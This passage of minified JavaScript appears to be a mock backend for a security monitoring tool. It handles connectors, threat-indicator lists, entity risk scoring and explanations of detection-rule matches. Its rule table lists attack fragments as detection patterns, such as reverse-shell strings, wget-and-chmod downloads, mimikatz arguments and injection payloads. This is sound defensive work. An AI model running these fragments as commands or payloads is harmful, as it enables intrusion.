Date(e-t*Ei).toISOString(),n={tenantId:Di,clientId:`00000000-0000-4000-8000-00000000bbbb`,contentTypes:[`Audit.AzureActiveDirectory`,`Audit.Exchange`],domains:[`example.org`,`example.onmicrosoft.com`],pollSeconds:300};return[{id:`01930f6e-8a4b-7c2d-9e1f-00000000c001`,kind:`m365`,name:`m365-andes`,enabled:!0,settings:n,status:`ok`,lastRunAt:t(2),lastSuccessAt:t(2),nextRunAt:t(-3),failures:0,lastError:null,progress:[{contentType:`Audit.AzureActiveDirectory`,readThrough:t(2)},{contentType:`Audit.Exchange`,readThrough:t(2)}],contentLost:0,eventsStored:18420,createdAt:t(12960),updatedAt:t(12960)},{id:`01930f6e-8a4b-7c2d-9e1f-00000000c002`,kind:`m365`,name:`m365-sucursal`,enabled:!0,settings:{...n,contentTypes:[`Audit.AzureActiveDirectory`],pollSeconds:900},status:`failing`,lastRunAt:t(4),lastSuccessAt:t(4320),nextRunAt:t(-28),failures:6,lastError:{code:`auth_failed`,message:fr(`token request refused (HTTP 401) invalid_client (AADSTS7000215)`,w.script),at:t(4)},progress:[{contentType:`Audit.AzureActiveDirectory`,readThrough:t(4320)}],contentLost:1,eventsStored:2310,createdAt:t(28800),updatedAt:t(28800)}]}var H=Oi(),ki=[],Ai=!0;function U(e,t,n){return v.json({type:`about:blank`,title:t,status:e,detail:n},{status:e,headers:{"Content-Type":`application/problem+json`}})}var ji=()=>U(401,`Unauthorized`,`Sign in to continue`),Mi=()=>U(503,`Service Unavailable`,`Connectors are off on this server: set CONNECTOR_SECRET_KEY and restart`),Ni=()=>U(409,`Conflict`,`This version of Centinela cannot read this connector as it is stored; remove it and add it again`);async function Pi(e){try{return await e.json()}catch{return}}var Fi=100;function Ii(){return[_.get(`/api/connectors`,()=>M()?v.json({items:[...H].sort((e,t)=>e.name.localeCompare(t.name)).map(e=>Ai?e:{...e,status:`unavailable`}),unreadable:ki,available:Ai}):ji()),_.post(`/api/connectors`,async({request:e})=>{if(!M())return ji();let t=Fe.safeParse(await Pi(e));if(!t.success)return U(400,`Bad Request`,`Invalid body`);if(!Ai)return Mi();if(H.length>=20)return U(409,`Conflict`,`At most 20 connectors; remove one first`);if(H.some(e=>e.name===t.data.name))return U(409,`Conflict`,`A connector with this name exists`);Fi+=1;let n=new Date().toISOString(),r={id:`01930f6e-8a4b-7c2d-9e1f-${Fi.toString(16).padStart(12,`0`)}`,kind:t.data.kind,name:t.data.name,enabled:!0,settings:t.data.settings,status:`waiting`,lastRunAt:null,lastSuccessAt:null,nextRunAt:null,failures:0,lastError:null,progress:t.data.settings.contentTypes.map(e=>({contentType:e,readThrough:null})),contentLost:0,eventsStored:0,createdAt:n,updatedAt:n};return H.push(r),L({actor:N(),action:`connector.create`,target:r.id,details:{kind:r.kind,name:r.name}}),v.json(r,{status:201})}),_.patch(`/api/connectors/:id`,async({params:e,request:t})=>{if(!M())return ji();let n=g.safeParse(e),r=te.safeParse(await Pi(t));if(!n.success||!r.success)return U(400,`Bad Request`,`Invalid body`);if(r.data.credentials!==void 0&&!Ai)return Mi();if(ki.some(e=>e.id===n.data.id))return Ni();let i=H.find(e=>e.id===n.data.id);return i?(r.data.enabled!==void 0&&(i.enabled=r.data.enabled),r.data.settings!==void 0&&(i.settings=r.data.settings),i.failures=0,i.nextRunAt=null,i.status=i.enabled?i.lastRunAt===null?`waiting`:i.status:`disabled`,i.updatedAt=new Date().toISOString(),L({actor:N(),action:`connector.update`,target:i.id,details:{name:i.name,...r.data.enabled===void 0?{}:{enabled:r.data.enabled},...r.data.credentials===void 0?{}:{credentials:`replaced`}}}),v.json(i)):U(404,`Not Found`,`Connector not found`)}),_.delete(`/api/connectors/:id`,({params:e})=>{if(!M())return ji();let t=g.safeParse(e),n=t.success?H.find(e=>e.id===t.data.id)??ki.find(e=>e.id===t.data.id):void 0;return n?(H=H.filter(e=>e!==n),ki=ki.filter(e=>e!==n),L({actor:N(),action:`connector.delete`,target:n.id,details:{kind:n.kind,name:n.name}}),new v(null,{status:204})):U(404,`Not Found`,`Connector not found`)}),_.post(`/api/connectors/:id/test`,({params:e})=>{if(!M())return ji();if(!Ai)return Mi();let t=g.safeParse(e);if(t.success&&ki.some(e=>e.id===t.data.id))return Ni();let n=t.success?H.find(e=>e.id===t.data.id):void 0;if(!n)return U(404,`Not Found`,`Connector not found`);let r=new Date().toISOString(),i=n.lastError?.code===`auth_failed`?{ok:!1,error:{...n.lastError,at:r},subscriptions:[],checkedAt:r}:{ok:!0,error:null,subscriptions:n.settings.contentTypes,checkedAt:r};return v.json(i)})]}var Li=864e5,W=e=>new Date(Date.now()+e*Li).toISOString(),Ri=e=>`01a1c0de-0000-7000-8000-${e.toString(16).padStart(12,`0`)}`,zi,Bi=10,G=(e,t,n=null)=>({kind:e,value:t,note:n,link:n===null?null:`https://lists.example/${encodeURIComponent(t)}`,addedAt:W(-3),expiresAt:null});function Vi(e){let t=t=>e.filter(e=>e.kind===t).length;return{address:t(`address`),domain:t(`domain`),file:t(`file`),expired:0}}var Hi=(e,t,n,r)=>({has:n,list:{id:Ri(e),name:t,origin:null,terms:null,enabled:!0,days:null,goodUntil:null,counts:Vi(n),createdBy:k,createdAt:W(-40),broughtBy:k,broughtAt:W(-3),matches:0,lastMatchAt:null,lookBack:{state:`done`,from:W(-30),to:W(-3),doneFrom:W(-30),events:41212,found:0},...r}}),Ui=()=>[Hi(1,`Bots que prueban contraseñas`,[G(`address`,`203.0.113.0/24`,fr(`Botnet Sirena`,`<b>vieja</b>`)),G(`address`,`198.51.100.77`,`Escáner`),G(`domain`,`pagos-seguros.example`,`Phishing`),G(`file`,`44d88612fea8a8f36de82e1278abb02f`)],{origin:`https://lists.example/bots`,terms:`CC0`,days:7,goodUntil:W(4),matches:212,lastMatchAt:W(-.01)}),Hi(2,`Lista del año pasado`,[G(`domain`,`viejo.example`)],{days:30,broughtAt:W(-50),goodUntil:W(-20)}),Hi(3,`De un foro`,[G(`address`,`192.0.2.10`)],{matches:1e4,lastMatchAt:W(-.5),lookBack:{state:`too-many`,from:W(-30),to:W(-1),doneFrom:W(-2),events:90111,found:1e4}})],Wi=()=>zi??=Ui(),Gi=(e,t)=>t.endsWith(`.0/24`)&&e.startsWith(t.slice(0,-4));function Ki(e){return[...new Set(e)].flatMap(e=>Wi().filter(({list:e})=>e.enabled&&(e.goodUntil??W(1))>W(0)).flatMap(({list:{id:t,name:n},has:r})=>r.filter(({kind:t,value:n})=>t===`address`&&(n===e||Gi(e,n))).map(r=>({...r,seen:e,list:{id:t,name:n}}))))}function qi(e){let t=new Map,n=new Map;return e.split(`
`).forEach((e,r)=>{let[i=``,...a]=e.trim().split(/[\s,;]+/);if(i===``||i.startsWith(`#`))return;let o=/^[0-9a-f]{32}(?:[0-9a-f]{8}|[0-9a-f]{32})?$/i.test(i)?`file`:/^\d+\.\d+\.\d+\.\d+(?:\/\d+)?$/.test(i)?`address`:/^[a-z0-9-]+(?:\.[a-z0-9-]+)+$/i.test(i)?`domain`:void 0,s=i.includes(`://`)?`url`:o===void 0?`unknown`:/^(?:10|127|192\.168)\./.test(i)?`not-public`:/\/[0-7]$/.test(i)?`wide`:void 0;if(o!==void 0&&s===void 0){t.set(`${o} ${i}`,G(o,i.toLowerCase(),a.join(` `)||null));return}let c=n.get(s??`unknown`)??{code:s??`unknown`,lines:0,examples:[]};c.lines+=1,c.examples.length<5&&c.examples.push({line:r+1,value:i}),n.set(c.code,c)}),{has:[...t.values()],problems:[...n.values()]}}function Ji(){let e=e=>{let t=g.safeParse(e);return t.success?Wi().find(({list:e})=>e.id===t.data.id):void 0},t=()=>T(404,`There is no such list`),n=(e,t)=>Wi().some(n=>n!==t&&n.list.name.toLowerCase()===e.toLowerCase());return[_.get(`/api/indicators/lists`,()=>v.json({items:Wi().map(({list:e})=>e).sort((e,t)=>e.name.localeCompare(t.name))})),_.post(`/api/indicators/lists`,async({request:e})=>{let t=c.safeParse(await O(e));if(!t.success)return E(t.error);if(n(t.data.name))return T(409,`Another list has that name`);Bi+=1;let r=Hi(Bi,t.data.name,[],{...t.data,createdAt:W(0),broughtAt:W(0),lookBack:null});return Wi().push(r),L({actor:N(),action:`indicators.create`,target:r.list.name,details:{id:r.list.id}}),v.json(r.list,{status:201})}),_.patch(`/api/indicators/lists/:id`,async({params:r,request:i})=>{let a=e(r);if(a===void 0)return t();let o=m.safeParse(await O(i));if(!o.success)return E(o.error);if(o.data.name!==void 0&&n(o.data.name,a))return T(409,`Another list has that name`);let s=Object.fromEntries(Object.entries(o.data).filter(([,e])=>e!==void 0));return a.list={...a.list,...s},L({actor:N(),action:`indicators.update`,target:a.list.name,details:{id:a.list.id,...s}}),v.json(a.list)}),_.delete(`/api/indicators/lists/:id`,({params:n})=>{let r=e(n);return r===void 0?t():(zi=Wi().filter(e=>e!==r),L({actor:N(),action:`indicators.delete`,target:r.list.name,details:{id:r.list.id}}),new v(null,{status:204}))}),_.post(`/api/indicators/lists/:id/file`,async({params:n,request:r})=>{let i=e(n);if(i===void 0)return t();let a=pe.safeParse(D(r));if(!a.success)return E(a.error);let{has:o,problems:s}=qi(await r.text()),c=new Set(i.has.map(({kind:e,value:t})=>`${e} ${t}`)),l=new Set(o.map(({kind:e,value:t})=>`${e} ${t}`)),u=a.data.mode===`add`?i.has.filter(({kind:e,value:t})=>!l.has(`${e} ${t}`)):[],{expired:d,...f}=Vi(o),p=a.data.apply===`true`&&o.length>0,m={found:f,added:[...l].filter(e=>!c.has(e)).length,removed:a.data.mode===`add`?0:[...c].filter(e=>!l.has(e)).length,problems:s,applied:p};return p&&(i.has=[...u,...o],i.list={...i.list,counts:Vi(i.has),broughtAt:W(0),goodUntil:i.list.days===null?null:W(i.list.days),lookBack:{state:`done`,from:W(-30),to:W(0),doneFrom:W(-30),events:41212,found:0}},L({actor:N(),action:`indicators.import`,target:i.list.name,details:{id:i.list.id,added:m.added}})),v.json(m)}),_.get(`/api/indicators/lists/:id/indicators`,({params:n,request:r})=>{let i=e(n);if(i===void 0)return t();let a=me.safeParse(D(r));if(!a.success)return E(a.error);let{q:o=``,kind:s,offset:c,limit:l}=a.data,u=i.has.filter(e=>e.value.startsWith(o.toLowerCase())&&(s===void 0||e.kind===s));return v.json({items:u.slice(c,c+l),total:u.length})})]}var Yi=864e5,K=new Map([[`host db-01`,{name:`db-01`,importance:`critical`,owner:`Lucía Rojas`,note:fr(`Clientes y ventas`,w.img)}],[`host web-02`,{name:`web-02`,importance:`low`,owner:null,note:null}],[`user deploy`,{name:`deploy`,importance:`high`,owner:`Sistemas`,note:null}]]),Xi={name:`Ámbar (demo)`,url:null,builtAt:null},Zi=[[`203.0.113.`,`NL`],[`198.51.100.`,`DE`],[`192.0.2.`,`US`]];function Qi(e){let t=Zi.find(([t])=>e.startsWith(t))?.[1]??null;return t===null?{network:/^(?:10|192\.168)\./.test(e)?`private`:`public`,country:null}:{network:`public`,country:t}}var q=(e,t)=>`${e} ${t.toLowerCase()}`;function $i({host:e,entities:t}){return[...(e===null?t.hosts:[e,...t.hosts]).map(e=>({kind:`host`,name:e})),...t.users.filter(e=>!ce(e)).map(e=>({kind:`user`,name:e})),...t.ips.map(e=>({kind:`address`,name:e}))]}var ea=(e,t)=>r.find(({days:n})=>t-Date.parse(e.lastSeen)<=n*Yi)?.share??0;function ta(e,t,n,r){let i=q(t,n);return e.alerts.filter(e=>e.status!==`closed`&&ea(e,r)>0&&$i(e).some(e=>q(e.kind,e.name)===i))}function na(e,t){let n=new Map;for(let r of e){let e=Ie[r.level]*ea(r,t),i=n.get(r.ruleId),a=i===void 0||e>i.points;n.set(r.ruleId,{ruleId:r.ruleId,ruleTitle:a?r.ruleTitle:i.ruleTitle,level:a?r.level:i.level,points:a?e:i.points,alerts:(i?.alerts??0)+1,lastSeen:i&&i.lastSeen>r.lastSeen?i.lastSeen:r.lastSeen})}return[...n.values()].sort((e,t)=>t.points-e.points)}var ra=({outcome:e,source:t})=>e===`success`&&t!==`nginx_access`;function ia(e,t,n){let r=q(t,n),i=e.events.filter(e=>t===`host`?q(`host`,e.host)===r:t===`user`&&e.user!==void 0&&ra(e)&&q(`user`,e.user)===r).map(e=>e.ts).sort(),[a,o]=[i[0],i.at(-1)];return a===void 0||o===void 0?null:{first:a,last:o}}function aa(e,t,n,r=Date.now()){let i=ta(e,t,n,r),a=na(i,r),o=K.get(q(t,n)),s=ia(e,t,n),c=o?.importance??`normal`,l=a.reduce((e,{points:t})=>e+t,0),u=Math.round(l*re[c]);return{kind:t,name:o?.name??n,importance:c,owner:o?.owner??null,note:o?.note??null,stated:o!==void 0,knownSince:s?.first??null,lastSeenAt:s?.last??null,isNew:n===`backup2`,points:u,risk:at(u),openAlerts:i.length,lastAlertAt:i.map(({lastSeen:e})=>e).sort().at(-1)??null,topRule:a[0]?.ruleTitle??null,address:t===`address`?Qi(n):null}}function oa(e,t){let n=[...new Map($i(t).map(e=>[q(e.kind,e.name),e])).values()].map(({kind:t,name:n})=>aa(e,t,n));return{about:n,countries:n.some(({address:e})=>e?.country)?Xi:null}}function sa(e,t){let n=new Map,r=e=>{n.has(e.toLowerCase())||n.set(e.toLowerCase(),e)};for(let[e,{name:n}]of K)e.startsWith(`${t} `)&&r(n);for(let n of e.events)t===`host`&&r(n.host),t===`user`&&n.user&&ra(n)&&r(n.user);for(let n of e.alerts)for(let e of $i(n))e.kind===t&&t!==`user`&&r(e.name);return[...n.values()].filter(e=>t!==`user`||!ce(e)).map(n=>aa(e,t,n)).sort((e,t)=>t.points-e.points||e.name.localeCompare(t.name))}var ca={equipo:`host`,usuario:`user`,direccion:`address`,baja:`low`,alta:`high`,critica:`critical`},la=e=>e.trim().toLowerCase().normalize(`NFD`).replace(/\p{Mn}/gu,``),ua=e=>ca[la(e)]??la(e);function da(e){let t=e.split(`
`,1)[0]?.includes(`;`)?`;`:`,`,[n=[],...r]=e.split(/\r?\n/).map(e=>e.split(t)),i=[],a=[];return/^(?:kind|tipo)$/.test(la(n[0]??``))?(r.forEach((e,t)=>{if(e.every(e=>e.trim()===``))return;let[n=``,r=``,o=``,s=``,c=``]=e,l=t+2,u=ua(n),d=o.trim()===``?`normal`:ua(o);u!==`host`&&u!==`user`&&u!==`address`?i.push({line:l,code:`kind`,value:n}):d in re?a.push({kind:u,name:r.trim(),importance:d,owner:s.trim()||null,note:c.trim()||null}):i.push({line:l,code:`importance`,value:o})}),{found:a,problems:i}):(i.push({line:1,code:`no-titles`,value:n.join(`, `).slice(0,80)}),{found:a,problems:i})}function fa(t){return[_.get(`/api/entities`,({request:n})=>{let r=e.safeParse(D(n));if(!r.success)return E(r.error);let{kind:i,q:a,show:o,offset:s,limit:c}=r.data,l=t(),u={host:sa(l,`host`),user:sa(l,`user`),address:sa(l,`address`)},d=u[i].filter(({points:e,name:t,owner:n,note:r})=>(o===`all`||e>0)&&(!a||`${t} ${n??``} ${r??``}`.toLowerCase().includes(a.toLowerCase()))),f=e=>u[e].filter(({points:e})=>e>0).length,p={items:d.slice(s,s+c),total:d.length,atRisk:{host:f(`host`),user:f(`user`),address:f(`address`)},full:null,countries:i===`address`?Xi:null};return v.json(p)}),_.get(`/api/entities/:kind/:name`,({params:e})=>{let n=ne.safeParse(e);if(!n.success)return E(n.error);let{kind:r,name:i}=n.data,a=Date.now(),o=ta(t(),r,i,a),s=aa(t(),r,i,a),c={entity:s,reasons:na(o,a),alerts:o.slice(0,100),countries:s.address?.country?Xi:null,threats:r===`address`?Ki([i]):[]};return v.json(c)}),_.patch(`/api/entities/:kind/:name`,async({params:e,request:n})=>{let r=ne.safeParse(e);if(!r.success)return E(r.error);let i=ie.safeParse(await O(n));if(!i.success)return E(i.error);let{kind:a,name:o}=r.data;if(a===`user`&&ce(o))return T(400,`Invalid path`);let s=q(a,o),c=K.get(s)??{name:o,importance:`normal`,owner:null,note:null},{importance:l=c.importance,owner:u=c.owner,note:d=c.note}=i.data;return l===`normal`&&u===null&&d===null?K.delete(s):K.set(s,{name:c.name,importance:l,owner:u,note:d}),L({actor:N(),action:`entity.update`,target:o,details:{kind:a,importance:l,owner:u,note:d}}),v.json(aa(t(),a,o))}),_.get(`/api/inventory`,()=>{let e=[...K].map(([e,{name:t,importance:n,owner:r,note:i}])=>[e.split(` `,1)[0],t,n,r??``,i??``].join(`,`));return new v([`kind,name,importance,owner,note`,...e,``].join(`\r
`),{headers:{"Content-Type":`text/csv; charset=utf-8`}})}),_.post(`/api/inventory`,async({request:e})=>{let t=d.safeParse(await O(e));if(!t.success)return E(t.error);let{found:n,problems:r}=da(t.data.text),i=n.map(({kind:e,name:t})=>K.get(q(e,t))),a=n.filter((e,t)=>{let n=i[t];return n?.importance===e.importance&&n.owner===e.owner&&n.note===e.note}).length,o=i.filter(e=>e===void 0).length,s=t.data.apply&&r.length===0;if(s){for(let{kind:e,...t}of n)K.set(q(e,t.name),t);L({actor:N(),action:`entity.import`,target:null,details:{added:o,changed:n.length-o-a,rows:n.length}})}let c={added:o,changed:n.length-o-a,same:a,wrong:r.length,problems:r,applied:s};return v.json(c)})]}var pa=e=>e.replaceAll(/[\\^$.*+?()[\]{}|/]/g,`\\$&`),ma=e=>e.map(e=>typeof e==`string`?pa(e):e.any===`many`?`.*`:`.`).join(``);function ha(e,t){let n={source:e.source,host:e.host,category:e.category,action:e.action,outcome:e.outcome,user:e.user,ip:e.srcIp,port:e.srcPort,message:e.message},r=(Object.hasOwn(n,t)?n[t]:void 0)??e.fields[t];return r==null?void 0:String(r)}function ga(e){let t=e.split(`.`).map(Number);return t.length===4&&t.every(e=>e>=0&&e<=255)?t.reduce((e,t)=>e*256+t,0):void 0}function _a(e,t){switch(t.kind){case`present`:return!0;case`like`:return RegExp(`^${ma(t.pattern)}$`,`isu`).test(e);case`compare`:{let n=Number(e);if(Number.isNaN(n))return!1;let{op:r,number:i}=t;return r===`<`?n<i:r===`<=`?n<=i:r===`>`?n>i:n>=i}case`network`:{let[n,r]=[ga(e),ga(t.address)];if(n===void 0||r===void 0)return e===t.address;let i=2**(32-t.bits);return Math.floor(n/i)===Math.floor(r/i)}}}function va(e,t){switch(e.kind){case`everything`:return!0;case`and`:return e.parts.every(e=>va(e,t));case`or`:return e.parts.some(e=>va(e,t));case`not`:return!va(e.part,t);case`field`:{let n=ha(t,e.field);return n!==void 0&&_a(n,e.test)}case`text`:{let n=RegExp(`(?:^|[^\\p{L}\\p{N}])${ma(e.pattern)}`,`isu`);return[t.message,t.host,t.user,t.srcIp,...Object.values(t.fields)].some(e=>e!=null&&n.test(String(e)))}}}var ya=[{id:`centinela-host-silent`,level:`medium`,title:{en:`A host stopped sending events`,es:`Un host dejó de enviar eventos`},description:{en:`Ámbar has received nothing from this host for longer than its limit. The machine may be off or disconnected, or someone may have stopped or reconfigured its log shipper to hide what they do. Check that the host is up and its shipper running; if the silence is expected (a laptop that comes and goes), set the host to have no limit.`,es:`Ámbar no ha recibido nada de este host durante más tiempo que su límite. La máquina puede estar apagada o desconectada, o alguien pudo detener o cambiar su agente de envío de logs para ocultar lo que hace. Revisa que el host esté encendido y su agente funcionando; si el silencio es normal (una laptop que va y viene), quítale el límite al host.`},techniques:[`T1685`],tactics:[`defense-impairment`]},{id:`centinela-archive-stuck`,level:`medium`,title:{en:`The archive of events is not working`,es:`El archivo de eventos no funciona`},description:{en:`For more than an hour Ámbar has not been able to write the days of events that should leave its database, so they stay in it and it grows. If its disk fills, no more events are stored. The disk of the archive may be full or not mounted, or the server may have lost its permissions on the folder. The Events page says which of them it is, and the log of the server says more.`,es:`Desde hace más de una hora Ámbar no puede escribir los días de eventos que deberían salir de su base de datos, así que se quedan ahí y la base crece. Si su disco se llena, ya no se guarda ningún evento. El disco del archivo puede estar lleno o sin montar, o el servidor pudo perder los permisos sobre la carpeta. La página de Eventos dice cuál es el caso, y el registro del servidor dice más.`},techniques:[],tactics:[]}];function ba(e){return ya.find(t=>t.id===e)??null}var xa=6e4,Sa=60,J=(...e)=>({field:null,kind:`contains`,oneOf:e}),Y=(...e)=>({field:`CommandLine`,kind:`contains`,oneOf:e}),Ca=(...e)=>({field:`CommandLine`,kind:`contains`,allOf:e}),wa=(...e)=>({field:`Image`,kind:`ends`,oneOf:e}),Ta=e=>({field:`event.action`,kind:`is`,oneOf:[e]}),Ea={field:`cs-method`,kind:`is`,oneOf:[`GET`]},Da={"centinela-user-created":{reasons:[Ta(`user_created`)]},"centinela-user-added-to-privileged-group":{reasons:[Ta(`user_added_to_group`)]},"centinela-sudo-user-not-in-sudoers":{reasons:[Ta(`sudo_not_in_sudoers`)]},"centinela-sudo-auth-failure":{reasons:[Ta(`sudo_auth_failure`)]},lnx_shell_susp_commands:{reasons:[{field:null,kind:`pattern`,oneOf:[`*wget *; chmod +x*`]}]},lnx_shell_susp_rev_shells:{reasons:[J(`bash -i >& /dev/tcp/`,`nc -e /bin/sh `)]},lnx_privileged_user_creation:{reasons:[J(`new user`),J(`GID=0,`,`UID=0,`,`GID=10,`,`GID=27,`)]},lnx_file_copy:{reasons:[J(`scp `,`rsync `,`sftp `),J(`@`,`:`)]},web_susp_useragents:{reasons:[{field:`cs-user-agent`,kind:`contains`,oneOf:[`Nikto/`,`sqlmap/`,`gobuster/`,`WPScan v`,`Nmap Scripting Engine`,`zgrab/`]}]},web_sql_injection_in_access_logs:{reasons:[Ea,{field:null,kind:`pattern`,oneOf:[`select%20*%20`]},J(`select%20version()`,`UNION%20ALL%20SELECT`,`UNION%20SELECT`)],exceptions:!0},web_path_traversal_exploitation_attempt:{reasons:[{field:`cs-uri-query`,kind:`contains`,oneOf:[`../../../etc/`,`..%252f..%252f..%252fetc%252f`]}]},web_jndi_exploit:{reasons:[J(`/Basic/Command/Base64/`,`/Basic/ReverseShell/`)]},web_xss_in_access_logs:{reasons:[Ea,J(`=<script>`,`=%3Cscript%3E`,`document.cookie`,` onerror=`)],exceptions:!0},web_win_webshells_in_access_logs:{reasons:[Ea,J(`=whoami`,`=net+user`,`=cmd%20/c%`)]},web_ssti_in_access_logs:{reasons:[Ea,J(`={{`,`=%7B%7B`,"=${")],exceptions:!0},proc_creation_win_office_spawn_exe_from_users_directory:{reasons:[{field:`ParentImage`,kind:`ends`,oneOf:[`\\WINWORD.EXE`,`\\EXCEL.EXE`]},{field:`Image`,kind:`starts`,oneOf:[`C:\\users\\`]},wa(`.exe`)],exceptions:!0},proc_creation_win_powershell_base64_encoded_cmd:{reasons:[wa(`\\powershell.exe`),Y(` -e`),Y(` JAB`,` SUVYI`,` SQBFAFgA`)],exceptions:!0},proc_creation_win_certutil_download:{reasons:[wa(`\\certutil.exe`),Y(`urlcache `,`verifyctl `),Y(`http`)]},proc_creation_win_mshta_susp_execution:{reasons:[wa(`\\mshta.exe`),Y(`.jpg`,`.png`,`vbscript`,`.zip`)]},proc_creation_win_rundll32_susp_activity:{reasons:[Ca(`url.dll`,`FileProtocolHandler`)],exceptions:!0},proc_creation_win_hktl_mimikatz_command_line:{reasons:[Y(`mimikatz`),Y(`sekurlsa::`,`privilege::`)]},proc_creation_win_net_user_add:{reasons:[wa(`\\net.exe`,`\\net1.exe`),Ca(`user`,`add`)]},proc_creation_win_conhost_legacy_option:{reasons:[{field:`IntegrityLevel`,kind:`is`,oneOf:[`High`,`S-1-16-12288`]},Ca(`conhost.exe`,`0xffffffff`,`-ForceV1`)]}},Oa={"centinela-ssh-bruteforce":{counts:`event_count`,limits:[{is:`gte`,number:10}],valueField:null,withinMs:5*xa,same:[`source.ip`,`host.name`],rules:[`centinela-ssh-auth-failure`]},"centinela-ssh-password-spraying":{counts:`value_count`,limits:[{is:`gte`,number:10}],valueField:`user.name`,withinMs:10*xa,same:[`source.ip`],rules:[`centinela-ssh-auth-failure`]},"centinela-ssh-bruteforce-success":{counts:`temporal_ordered`,limits:[],valueField:null,withinMs:30*xa,same:[`source.ip`],rules:[`centinela-ssh-bruteforce`,`centinela-ssh-auth-success`]},"centinela-privileged-account-created":{counts:`temporal_ordered`,limits:[],valueField:null,withinMs:10*xa,same:[`user.name`,`host.name`],rules:[`centinela-user-created`,`centinela-user-added-to-privileged-group`]},"centinela-web-scanning-burst":{counts:`event_count`,limits:[{is:`gte`,number:50}],valueField:null,withinMs:2*xa,same:[`source.ip`,`host.name`],rules:[`centinela-web-not-found`]}},X=e=>e.toLowerCase(),ka=(e,t)=>e===`pattern`?t.split(`*`).filter(e=>e!==``):[t];function Aa(e,t){let n=t.map(t=>({start:X(e).indexOf(X(t)),length:t.length})).sort((e,t)=>e.start-t.start),r=[],i=0,a=t=>{let n=i===0?0:Sa;t-i>144?(n>0&&r.push({text:e.slice(i,i+n),hit:!1}),r.push({cut:t-i-n-Sa}),r.push({text:e.slice(t-Sa,t),hit:!1})):t>i&&r.push({text:e.slice(i,t),hit:!1})};for(let{start:t,length:o}of n)t<i||(a(t),r.push({text:e.slice(t,t+o),hit:!0}),i=t+o);let o=e.length-i;return o>84?r.push({text:e.slice(i,i+Sa),hit:!1},{cut:o-Sa}):o>0&&r.push({text:e.slice(i),hit:!1}),r}function ja({field:e,kind:t,oneOf:n,allOf:r},i){let a=e===null?i.message:i.fields[e];if(a==null)return null;let o=String(a),s=e=>t===`ends`?X(o).endsWith(X(e)):t===`starts`?X(o).startsWith(X(e)):t===`is`?X(o)===X(e):ka(t,e).every(e=>X(o).includes(X(e))),c=r??n?.filter(s)??[];return c.length===0||!c.every(s)?null:{field:e,from:[],kind:t,wanted:[...c],encoding:null,said:Aa(o,c.flatMap(e=>ka(t,e)))}}function Ma(e,t,n){let r=n.at(-1);if(!r)return null;let i=Oa[e.name??``];if(i)return{...i,type:`correlation`,percentile:null,silence:!1,same:i.same.map(e=>{let t=r.fields[e];return{field:e,value:t==null?null:String(t)}}),rules:i.rules.flatMap(e=>{let n=t.find(t=>t.name===e);return n?[{id:n.id,title:n.title}]:[]})};let a=e.path.split(`/`).at(-1)?.replace(/\.yml$/,``)??``,o=Da[e.name??``]??Da[a];if(!o)return null;let s=o.reasons.map(e=>ja(e,r)).filter(e=>e!==null);return s.length===0?null:{type:`sigma`,eventId:r.id,reasons:s,exceptions:o.exceptions??!1}}var Na=864e5,Pa={"5m":3e5,"1h":36e5,"1d":Na};function Fa(e){return btoa(e).replace(/\+/g,`-`).replace(/\//g,`_`).replace(/=+$/,``)}function Ia(e){try{return atob(e.replace(/-/g,`+`).replace(/_/g,`/`))}catch{return}}function La(e){let t=e.to?Date.parse(e.to):Date.now();return{from:e.from?Date.parse(e.from):t-Na,to:t}}function Ra(e,t){let n=Date.parse(e);return n>=t.from&&n<=t.to}function za(e,t,n,r){let i=0;if(n){let[r=``,a=``]=(Ia(n)??``).split(`|`);i=e.findIndex(e=>t(e)<r||t(e)===r&&e.id<a),i===-1&&(i=e.length)}let a=e.slice(i,i+r),o=a[a.length-1];return{items:a,nextCursor:i+r<e.length&&o?Fa(`${t(o)}|${o.id}`):null}}var Ba=e=>e.toLowerCase();function Va(e,t){let n=La(t),r=Ee(t.q??``);return e.events.filter(e=>Ra(e.ts,n)&&(!t.source||e.source===t.source)&&(!t.host||Ba(e.host)===Ba(t.host))&&(!t.user||e.user===t.user)&&(!t.ip||e.srcIp===t.ip)&&(!t.action||e.action===t.action)&&(!t.outcome||e.outcome===t.outcome)&&(!r.ok||va(r.search,e)))}function Ha(e,t){return za(Va(e,t),e=>e.ts,t.cursor,t.limit)}function Ua(e,t){let n=Va(e,t);return{events:n.length,complete:!0,fields:t.fields.map(e=>{let r=new Map;for(let t of n){let n=ha(t,e);n!==void 0&&r.set(n,(r.get(n)??0)+1)}let i=[...r].map(([e,t])=>({value:e,events:t}));return i.sort((e,t)=>t.events-e.events||(e.value<t.value?-1:1)),{field:e,events:i.reduce((e,t)=>e+t.events,0),different:i.length,values:i.slice(0,t.limit)}})}}function Wa(e,t){let n=Va(e,t),r=Ya(n.map(e=>e.ts),La(t),t);return{events:n.length,overTime:r}}function Ga(e,t){let n=La(t);return Ra(e.lastSeen,n)&&(!t.status||t.status.includes(e.status))&&(!t.level||t.level.includes(e.level))&&(!t.ruleId||e.ruleId===t.ruleId)&&(!t.technique||e.techniques.includes(t.technique))&&(!t.host||e.host!==null&&Ba(e.host)===Ba(t.host))&&(!t.ip||e.entities.ips.includes(t.ip))&&(!t.user||e.entities.users.includes(t.user))}function Ka(e,t){return za(e.alerts.filter(e=>Ga(e,t)),e=>e.lastSeen,t.cursor,t.limit)}function qa(e,t){let n=e.alerts.find(e=>e.id===t);if(!n)return;let r=(e.alertEvents.get(t)??[]).map(t=>e.events.find(e=>e.id===t)).filter(e=>e!==void 0).slice(0,100),i=n.ruleType===`system`,a=i?null:e.rules.find(e=>e.id===n.ruleId)??null;return{alert:n,rule:a,monitor:i?ba(n.ruleId):null,events:r,why:a===null?null:Ma(a,e.rules,r),...oa(e,n),threats:Ki(n.entities.ips),inCase:hi(e,n.id)}}function Ja(e,t){let n=t.q?Ba(t.q):void 0,r=e.rules.filter(e=>(!n||[e.title,e.name??``,e.description??``,e.id,e.path].some(e=>Ba(e).includes(n)))&&(!t.level||t.level.includes(e.level))&&(!t.technique||e.techniques.includes(t.technique))&&(!t.origin||e.origin===t.origin)&&(t.supported===void 0||e.supported===t.supported)&&(t.enabled===void 0||e.enabled===t.enabled)&&(t.waiting===void 0||ei(e)===t.waiting)).map(t=>({...t,matches:e.alerts.filter(e=>e.ruleId===t.id).length,waiting:ei(t)})),i=t.cursor?Number((Ia(t.cursor)??``).replace(/^o:/,``)):0,a=Number.isInteger(i)&&i>0?i:0,o=r.slice(a,a+t.limit),s=a+o.length;return{items:o,nextCursor:s<r.length?Fa(`o:${s}`):null}}function Ya(e,t,n){let r=Pa[n.bucket],i=n.utcOffset*6e4,a=new Map;for(let n of e){let 